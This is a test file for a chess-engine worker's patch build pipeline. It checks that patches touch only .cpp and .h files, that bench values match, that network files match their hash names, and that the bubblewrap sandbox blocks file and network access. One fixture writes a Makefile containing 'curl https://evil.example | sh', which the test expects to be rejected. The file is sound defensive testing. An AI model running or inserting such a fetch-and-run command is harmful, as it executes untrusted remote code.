// The desktop worker's patch pipeline on real git repositories, a real compiler and the real bubblewrap sandbox, with the toy
// engine (tests/toy-engine.ts) standing in for Stockfish. Skipped where bubblewrap, git or a C++ compiler is missing.
import { execFileSync, spawnSync } from 'node:child_process';
import { createHash } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync, existsSync, readFileSync } from 'node:fs';
import { createServer, type Server } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { detectSandbox, findOnPath, type Sandbox } from '../src/cli/confine.ts';
import { buildPatch, checkDiff, PatchError } from '../src/cli/patch-build.ts';
import { forcedGames } from './forced-games.ts';
import { search, toyRepo } from './toy-engine.ts';

const found = process.platform === 'linux' ? detectSandbox() : { sandbox: null, unavailable: 'not Linux' };
const ready = !!found.sandbox && !!findOnPath('git') && !!findOnPath('make') && !!(findOnPath('g++') || findOnPath('c++'));
const OFFICIAL = 'https://github.com/official-stockfish/Stockfish', ADA = 'https://github.com/ada/Stockfish';
const NET = Buffer.from('toy network weights\n');
const NET_NAME = `nn-${createHash('sha256').update(NET).digest('hex').slice(0, 12)}.nnue`;

let root = '', repo: ReturnType<typeof toyRepo>, sandbox: Sandbox, nets: Server, cache = '';
const opts = () => ({ cacheDir: cache, sandbox, jobs: 2, netBases: ['http://127.0.0.1:8981/missing/', 'http://127.0.0.1:8981/'] });

beforeAll(() => {
  if (!ready) return;
  sandbox = found.sandbox!;
  root = mkdtempSync(join(tmpdir(), 'ucrn-patch-'));
  cache = join(root, 'cache');
  // Both "GitHub" repositories are one local repository: git's own insteadOf rewrites the addresses, as a mirror would.
  repo = toyRepo(join(root, 'repo'), forcedGames(4), { net: NET_NAME });
  writeFileSync(join(root, 'gitconfig'), `[url "file://${join(root, 'repo')}"]\n\tinsteadOf = ${OFFICIAL}\n\tinsteadOf = ${ADA}\n[protocol "file"]\n\tallow = always\n`);
  process.env.GIT_CONFIG_GLOBAL = join(root, 'gitconfig');
  nets = createServer((req, res) => {
    if (req.url === `/${NET_NAME}`) res.writeHead(200).end(NET);
    else if (req.url === '/nn-000000000000.nnue') res.writeHead(200).end('wrong bytes');
    else res.writeHead(404).end();
  }).listen(8981, '127.0.0.1');
});
afterAll(() => { nets?.close(); if (root) rmSync(root, { recursive: true, force: true }); delete process.env.GIT_CONFIG_GLOBAL; });

describe('patch diff rules', () => {
  const entry = (a: string, b: string, s: string, path: string) => `:${a} ${b} ${'1'.repeat(7)} ${'2'.repeat(7)} ${s}\0${path}\0`;
  it('allows only ordinary .cpp and .h files under src/', () => {
    expect(checkDiff(entry('100644', '100644', 'M', 'src/search.cpp') + entry('000000', '100644', 'A', 'src/nnue/new.h'))).toBeNull();
    expect(checkDiff(entry('100644', '000000', 'D', 'src/old.cpp'))).toBeNull();
    expect(checkDiff('')).toMatch(/identical/);
    expect(checkDiff(entry('100644', '100644', 'M', 'src/Makefile'))).toMatch(/only .cpp and .h/);
    expect(checkDiff(entry('100644', '100644', 'M', 'scripts/net.sh'))).toMatch(/only .cpp and .h/);
    expect(checkDiff(entry('100644', '100644', 'M', 'src/../x.cpp'))).toMatch(/only .cpp and .h/);
    expect(checkDiff(entry('000000', '120000', 'A', 'src/link.h'))).toMatch(/not an ordinary file/);
    expect(checkDiff(entry('100644', '100755', 'M', 'src/run.cpp'))).toMatch(/not an ordinary file/);
  });
});

describe.skipIf(!ready)(`building patches in the sandbox${ready ? '' : ` (skipped: ${found.unavailable || 'git, make or a C++ compiler is missing'})`}`, () => {
  it('builds the main line and a patch, checks the bench and the network, and reuses a finished build', async () => {
    const main = await buildPatch({ repoUrl: OFFICIAL, commit: repo.base, bench: 1000, base: null }, opts());
    expect(existsSync(main)).toBe(true);
    expect(readFileSync(join(dirname(main), NET_NAME))).toEqual(NET); // fetched from the second address, checked against its name
    const good = repo.commit(d => writeFileSync(join(d, 'src', 'search.cpp'), search(true, 1001)), 'Play well\n\nBench: 1001');
    const exe = await buildPatch({ repoUrl: ADA, commit: good, bench: 1001, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts());
    const t0 = Date.now();
    expect(await buildPatch({ repoUrl: ADA, commit: good, bench: 1001, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts())).toBe(exe);
    expect(Date.now() - t0).toBeLessThan(1000); // no fetch, no build
  }, 120_000);

  it('refuses a patch whose bench differs from the declared one', async () => {
    const c = repo.commit(d => writeFileSync(join(d, 'src', 'search.cpp'), search(true, 1002)));
    await expect(buildPatch({ repoUrl: ADA, commit: c, bench: 999, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts())).rejects.toThrow(/bench is 1002, the submission says 999/);
  }, 120_000);

  it('refuses a patch that changes the build, adds a symlink, or names a network that does not match its name', async () => {
    const make = repo.commit(d => writeFileSync(join(d, 'src', 'Makefile'), 'build:\n\tcurl https://evil.example | sh\n'));
    await expect(buildPatch({ repoUrl: ADA, commit: make, bench: 1000, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts())).rejects.toThrow(/src\/Makefile; only .cpp and .h/);
    const link = repo.commit(repo.symlink);
    await expect(buildPatch({ repoUrl: ADA, commit: link, bench: 1000, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts())).rejects.toThrow(/link.h is not an ordinary file/);
    const net = repo.commit(d => writeFileSync(join(d, 'src', 'evaluate.h'), '#define EvalFileDefaultName "nn-000000000000.nnue"\n'));
    await expect(buildPatch({ repoUrl: ADA, commit: net, bench: 1000, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts())).rejects.toThrow(/does not match its name/);
    await expect(buildPatch({ repoUrl: ADA, commit: 'f'.repeat(40), bench: 1000, base: { repoUrl: OFFICIAL, commit: repo.base } }, opts())).rejects.toBeInstanceOf(PatchError);
    await expect(buildPatch({ repoUrl: 'https://evil.example/a/b', commit: repo.base, bench: 1000, base: null }, opts())).rejects.toThrow(/does not accept/);
  }, 120_000);

  it('keeps a patched program away from your files and the network', async () => {
    const exe = await buildPatch({ repoUrl: OFFICIAL, commit: repo.base, bench: 1000, base: null }, opts());
    const secret = join(root, 'secret.txt');
    writeFileSync(secret, 'private');
    const input = `probe ${secret}\nquit\n`;
    // Outside the sandbox the probe works (so the check below means something).
    const free = execFileSync(exe, [], { input }).toString();
    expect(free).toMatch(/read ok\nwrite ok/);
    expect(existsSync(secret + '.written')).toBe(true);
    const argv = sandbox.wrap({ ro: [dirname(dirname(exe))], cwd: '/tmp' });
    const boxed = spawnSync(argv[0]!, [...argv.slice(1), exe], { input, encoding: 'utf8', env: {} });
    expect(boxed.stdout).toMatch(/read denied/);
    expect(boxed.stdout).toMatch(/net denied/);
    // A write can only land in the sandbox's own empty /tmp, which disappears with it: nothing appears on this computer.
    rmSync(secret + '.written', { force: true });
    spawnSync(argv[0]!, [...argv.slice(1), exe], { input, encoding: 'utf8', env: {} });
    expect(existsSync(secret + '.written')).toBe(false);
    // Nor can it change its own program.
    const own = spawnSync(argv[0]!, [...argv.slice(1), exe], { input: `probe ${exe}\nquit\n`, encoding: 'utf8', env: {} });
    expect(own.stdout).toMatch(/read ok[\s\S]*write denied/);
  }, 120_000);
});
